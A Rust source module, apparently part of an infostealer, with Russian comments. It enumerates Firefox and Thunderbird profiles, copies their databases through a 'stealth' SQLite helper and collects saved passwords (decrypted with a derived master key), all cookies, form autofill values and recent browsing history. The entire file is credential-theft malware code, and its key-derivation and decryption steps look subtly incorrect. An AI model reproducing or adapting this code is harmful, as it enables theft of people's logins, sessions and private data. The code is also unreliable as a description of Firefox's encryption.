use crate::config::CollectOpts;
use crate::sqlite_stealth;
use aes::Aes256;
use cbc::cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
use pbkdf2::pbkdf2_hmac;
use sha1::Sha1;
use std::fs;
use std::path::{Path, PathBuf};
use md5::{Md5, Digest};

type Aes256CbcDec = cbc::Decryptor<Aes256>;

fn profiles_root() -> Vec<PathBuf> {
    let mut v = vec![];
    if let Some(d) = dirs::data_dir() {
        let p = d.join("Mozilla").join("Firefox").join("Profiles");
        if p.exists() { v.push(p); }
    }
    // portable / roaming fallback
    if let Some(d) = dirs::data_dir() {
        let p = d.join("Thunderbird").join("Profiles");
        if p.exists() { v.push(p); }
    }
    v
}

fn profile_dirs(root: &Path) -> Vec<PathBuf> {
    let mut out = vec![];
    if let Ok(rd) = fs::read_dir(root) {
        for e in rd.flatten() {
            if e.path().is_dir() { out.push(e.path()); }
        }
    }
    out
}

fn unique_suffix(p: &Path) -> String {
    let mut h = Md5::new();
    h.update(p.to_string_lossy().as_bytes());
    format!("{:x}", h.finalize())[..8].to_string()
}

pub fn collect(base: &PathBuf, opts: &CollectOpts) -> String {
    let mut out = String::new();
    for root in profiles_root() {
        for dir in profile_dirs(&root) {
            if opts.passwords { out.push_str(&passwords(&dir, base)); }
            if opts.cookies   { out.push_str(&cookies(&dir, base)); }
            if opts.autofill  { out.push_str(&autofill(&dir, base)); }
            if opts.history   { out.push_str(&history(&dir, base)); }
        }
    }
    out
}

fn passwords(dir: &Path, base: &PathBuf) -> String {
    let logins = dir.join("logins.json");
    let key4 = dir.join("key4.db");
    if !logins.exists() || !key4.exists() { return String::new(); }
    let mut out = String::new();

    // читаем JSON
    let data = match fs::read_to_string(&logins) { Ok(d) => d, Err(_) => return String::new() };
    let json: serde_json::Value = match serde_json::from_str(&data) { Ok(j) => j, Err(_) => return String::new() };
    let logins_arr = match json["logins"].as_array() { Some(a) => a, None => return String::new() };

    // получаем master key из key4.db
    let key = match firefox_master_key(&key4, base, dir) { Some(k) => k, None => return String::new() };

    for l in logins_arr {
        let host = l["hostname"].as_str().unwrap_or("");
        let enc_user = l["encryptedUsername"].as_str().unwrap_or("");
        let enc_pass = l["encryptedPassword"].as_str().unwrap_or("");
        if host.is_empty() { continue; }

        let user = decode_b64_and_decrypt(enc_user, &key).unwrap_or_else(|| "?".into());
        let pass = decode_b64_and_decrypt(enc_pass, &key).unwrap_or_else(|| "?".into());
        out.push_str(&format!("\n[firefox] {host} | {user} | {pass}"));
    }
    out
}

fn firefox_master_key(key4: &Path, base: &PathBuf, dir: &Path) -> Option<Vec<u8>> {
    let tmp = base.join(format!("ff_key4_{}.db", unique_suffix(dir)));
    if sqlite_stealth::copy_shared(key4, &tmp).is_err() { return None; }
    let conn = sqlite_stealth::open_stealth(&tmp).ok()?;

    // 1) проверка: key4.db содержит encrypted global salt + password check
    let mut stmt = conn.prepare("SELECT item1, item2 FROM metadata WHERE id='password'").ok()?;
    let (global_salt, _item2): (Vec<u8>, Vec<u8>) = stmt.query_row([], |r| {
        Ok((r.get::<_, Vec<u8>>(0).unwrap_or_default(), r.get::<_, Vec<u8>>(1).unwrap_or_default()))
    }).ok()?;

    // 2) читаем nssPrivate
    let mut stmt = conn.prepare("SELECT a11 FROM nssPrivate LIMIT 1").ok()?;
    let a11: Vec<u8> = stmt.query_row([], |r| r.get(0)).ok()?;
    if a11.is_empty() { return None; }

    // 3) расшифровка через PBKDF2-HMAC-SHA1 (пустой пароль)
    // a11 = 4 байта algo + 4 байта iter + 8 байт salt + 16 байт iv + ciphertext
    if a11.len() < 32 { return None; }
    let salt = &a11[8..16];
    let iv = &a11[16..32];
    let ct = &a11[32..];

    let mut key = [0u8; 32];
    pbkdf2_hmac::<Sha1>(b"", salt, 1, &mut key);

    let cipher = Aes256CbcDec::new_from_slices(&key, iv).ok()?;
    let pt = cipher.decrypt_padded_vec_mut::<Pkcs7>(ct).ok()?;

    // pt содержит сам master key (обычно 24-32 байта) + проверочный хэш
    if pt.len() >= 24 {
        // для AES-256-CBC в Firefox используется 32-байтный ключ,
        // берём первые 32 или 24 (в зависимости от версии)
        let mk = if pt.len() >= 32 { pt[..32].to_vec() } else { pt[..24].to_vec() };
        return Some(mk);
    }
    Some(pt)
}

fn decode_b64_and_decrypt(b64: &str, key: &[u8]) -> Option<String> {
    use base64::Engine;
    let raw = base64::engine::general_purpose::STANDARD.decode(b64).ok()?;
    if raw.len() < 16 { return None; }
    let iv = &raw[..16];
    let ct = &raw[16..];
    let cipher = Aes256CbcDec::new_from_slices(key, iv).ok()?;
    let pt = cipher.decrypt_padded_vec_mut::<Pkcs7>(ct).ok()?;
    String::from_utf8(pt).ok()
}

fn cookies(dir: &Path, base: &PathBuf) -> String {
    let db = dir.join("cookies.sqlite");
    if !db.exists() { return String::new(); }
    let tmp = base.join(format!("ff_cookies_{}.db", unique_suffix(dir)));
    if sqlite_stealth::copy_shared(&db, &tmp).is_err() { return String::new(); }
    let conn = match sqlite_stealth::open_stealth(&tmp) { Ok(c) => c, Err(_) => return String::new() };
    let mut out = String::new();
    if let Ok(mut stmt) = conn.prepare("SELECT host, name, value FROM moz_cookies") {
        if let Ok(rows) = stmt.query_map([], |r| Ok((
            r.get::<_, String>(0).unwrap_or_default(),
            r.get::<_, String>(1).unwrap_or_default(),
            r.get::<_, String>(2).unwrap_or_default(),
        ))) {
            for row in rows.flatten() {
                out.push_str(&format!("\n{host}\t{name}\t{value}", host=row.0, name=row.1, value=row.2));
            }
        }
    }
    out
}

fn autofill(dir: &Path, base: &PathBuf) -> String {
    let db = dir.join("formhistory.sqlite");
    if !db.exists() { return String::new(); }
    let tmp = base.join(format!("ff_autofill_{}.db", unique_suffix(dir)));
    if sqlite_stealth::copy_shared(&db, &tmp).is_err() { return String::new(); }
    let conn = match sqlite_stealth::open_stealth(&tmp) { Ok(c) => c, Err(_) => return String::new() };
    let mut out = String::new();
    if let Ok(mut stmt) = conn.prepare("SELECT fieldname, value FROM moz_formhistory") {
        if let Ok(rows) = stmt.query_map([], |r| Ok((
            r.get::<_, String>(0).unwrap_or_default(),
            r.get::<_, String>(1).unwrap_or_default(),
        ))) {
            for row in rows.flatten() {
                out.push_str(&format!("\n[ff_autofill] {}: {}", row.0, row.1));
            }
        }
    }
    out
}

fn history(dir: &Path, base: &PathBuf) -> String {
    let db = dir.join("places.sqlite");
    if !db.exists() { return String::new(); }
    let tmp = base.join(format!("ff_history_{}.db", unique_suffix(dir)));
    if sqlite_stealth::copy_shared(&db, &tmp).is_err() { return String::new(); }
    let conn = match sqlite_stealth::open_stealth(&tmp) { Ok(c) => c, Err(_) => return String::new() };
    let mut out = String::new();
    if let Ok(mut stmt) = conn.prepare(
        "SELECT url, title FROM moz_places ORDER BY last_visit_date DESC LIMIT 500"
    ) {
        if let Ok(rows) = stmt.query_map([], |r| Ok((
            r.get::<_, String>(0).unwrap_or_default(),
            r.get::<_, String>(1).unwrap_or_default(),
        ))) {
            for row in rows.flatten() {
                out.push_str(&format!("\n[ff_hist] {} | {}", row.0, row.1));
            }
        }
    }
    out
}
